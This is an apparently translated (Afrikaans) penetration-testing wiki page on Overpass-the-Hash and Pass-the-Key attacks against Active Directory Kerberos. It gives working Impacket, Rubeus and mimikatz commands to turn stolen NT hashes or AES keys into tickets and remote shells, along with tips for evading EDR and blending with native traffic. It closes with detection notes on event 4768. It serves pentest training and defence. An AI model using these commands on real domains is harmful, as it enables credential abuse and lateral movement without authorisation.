# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Deurhashing/Deursleutel

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="overpass-the-hashpass-the-key-ptk"></span>Oorbrug die hash/gee die sleutel deur (PTK)

Die **Oorbrug die hash/gee die sleutel deur (PTK)** -aanval is ontwerp vir omgewings waar die tradisionele NTLM-protokol beperk word en Kerberos-verifikasie voorkeur geniet. Hierdie aanval benut ’n gebruiker se NTLM-hash of AES-sleutels om Kerberos-kaartjies aan te vra, wat ongemagtigde toegang tot hulpbronne binne ’n netwerk moontlik maak.

Streng gesproke:

- **Oorbrug-die-hash** beteken gewoonlik dat die **NT-hash** met behulp van die **RC4-HMAC** -Kerberos-sleutel in ’n Kerberos-TGT omgeskakel word.
- **Sleutel-deurgee** is die meer algemene weergawe, waar jy reeds ’n Kerberos-sleutel soos **AES128/AES256** het en direk daarmee ’n TGT aanvra.

Hierdie verskil is belangrik in versterkte omgewings: as **RC4 gedeaktiveer is** of die KDC dit nie meer as vanselfsprekend aanvaar nie, is die **NT-hash alleen nie genoeg nie** en het jy ’n **AES-sleutel** nodig (of die gewone tekswagwoord om dit af te lei).

Om hierdie aanval uit te voer, moet jy aanvanklik die NTLM-hash of wagwoord van die geteikende gebruiker se rekening verkry. Sodra hierdie inligting bekom is, kan ’n Ticket Granting Ticket (TGT) vir die rekening verkry word, sodat die aanvaller toegang kan kry tot dienste of masjiene waarvoor die gebruiker toestemmings het.

Die proses kan met die volgende opdragte begin word:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

Vir situasies wat AES256 vereis, kan die `-aesKey [AES key]`-opsie gebruik word:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py` ondersteun ook die regstreekse aanvraag van ’n **dienskaartjie deur ’n AS-REQ** met `-service <SPN>`, wat nuttig kan wees wanneer jy ’n kaartjie vir ’n spesifieke SPN wil hê sonder ’n bykomende TGS-REQ:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Daarbenewens kan die verkrygde kaartjie met verskeie nutsprogramme gebruik word, waaronder `smbexec.py` of `wmiexec.py`, wat die omvang van die aanval vergroot.

Probleme soos _PyAsn1Error_ of _KDC cannot find the name_ word gewoonlik opgelos deur die Impacket-biblioteek by te werk of die gasheernaam in plaas van die IP-adres te gebruik, sodat dit met die Kerberos-KDC versoenbaar is.

’n Alternatiewe opdragreeks met Rubeus.exe toon ’n ander aspek van hierdie tegniek:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Hierdie metode weerspieël die **Sleutel-deurgee** -benadering, met die klem op die oorneem en direkte gebruik van die kaartjie vir verifikasie. In die praktyk:

- `Rubeus asktgt` stuur self die **rou Kerberos-AS-REQ/AS-REP** en het **nie** administrateurregte nodig nie, tensy jy ’n ander aanmeldsessie met `/luid` wil teiken of ’n afsonderlike sessie met `/createnetonly` wil skep.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` plaas geloofsbrondmateriaal in ’n aanmeldsessie en raak dus aan **LSASS**, waarvoor gewoonlik plaaslike administrateurregte of `SYSTEM` nodig is; dit is ook opvallender vanuit ’n EDR-perspektief.

Voorbeelde met Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Om aan operasionele sekuriteitsvereistes te voldoen en AES256 te gebruik, kan die volgende opdrag toegepas word:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` is relevant omdat verkeer wat deur Rubeus gegenereer word effens verskil van oorspronklike Windows-Kerberos-verkeer. Let ook daarop dat `/opsec` vir **AES256** -verkeer bedoel is; om dit met RC4 te gebruik, vereis gewoonlik `/force`, wat die doel grotendeels verydel omdat **RC4 in moderne domeine self ’n sterk aanduiding is**.

## <span class="translation-source-anchor" id="detection-notes"></span>Notas oor opsporing

Elke TGT-versoek genereer **gebeurtenis `4768`** op die DC. In huidige Windows-weergawes bevat hierdie gebeurtenis nuttiger velde as wat ouer beskrywings aandui:

- `TicketEncryptionType` dui aan watter enkripsietipe vir die uitgereikte TGT gebruik is. Tipiese waardes is `0x17` vir **RC4-HMAC**, `0x11` vir **AES128**, en `0x12` vir **AES256**.<sup>[[3]](#references)</sup>
- Opgedateerde gebeurtenisse stel ook `SessionKeyEncryptionType`, `PreAuthEncryptionType` en die kliënt se geadverteerde enkripsietipes bloot, wat help om **werklike RC4-afhanklikheid** van verwarrende verouderde verstekwaardes te onderskei.
- Om `0x17` in ’n moderne omgewing te sien, is ’n goeie aanduiding dat die rekening, gasheer of KDC-terugvalpad steeds RC4 toelaat en dus meer geskik is vir NT-hash-gebaseerde Over-Pass-the-Hash.

Microsoft verminder RC4-verstekgedrag geleidelik sedert die Kerberos-versterkingsopdaterings van November 2022, en die huidige gepubliseerde riglyne is om **RC4 teen die einde van Q2 2026 as die verstekaanvaarde enkripsietipe vir AD DC’s te verwyder**. Vanuit ’n aanvallende perspektief beteken dit dat **Pass-the-Key met AES** toenemend die betroubare metode is, terwyl klassieke **OpTH wat slegs NT-hashes gebruik** al hoe meer sal misluk in omgewings met versterkte sekuriteit.<sup>[[3]](#references)</sup>

Vir meer besonderhede oor Kerberos-enkripsietipes en verwante kaartjiegedrag, kyk na:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>’n Sluwer weergawe

> [!WARNING]
> Elke aanmeldingsessie kan net een aktiewe TGT op ’n slag hê, wees dus versigtig.

1. Skep ’n nuwe aanmeldingsessie met **`make_token`** vanuit Cobalt Strike.
2. Gebruik dan Rubeus om ’n TGT vir die nuwe aanmeldingsessie te genereer sonder om die bestaande een te beïnvloed.

Jy kan soortgelyke isolasie vanuit Rubeus self verkry met ’n opofferende **aanmeldingstipe 9** -sessie:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Dit voorkom dat die huidige sessie se TGT oorskryf word en is gewoonlik veiliger as om die kaartjie in jou bestaande aanmeldingsessie in te voer.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Tarlogic - Kerberos (II): Hoe om Kerberos aan te val?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (GitHub-bewaarplek)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Bespeur en herstel RC4-gebruik in Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

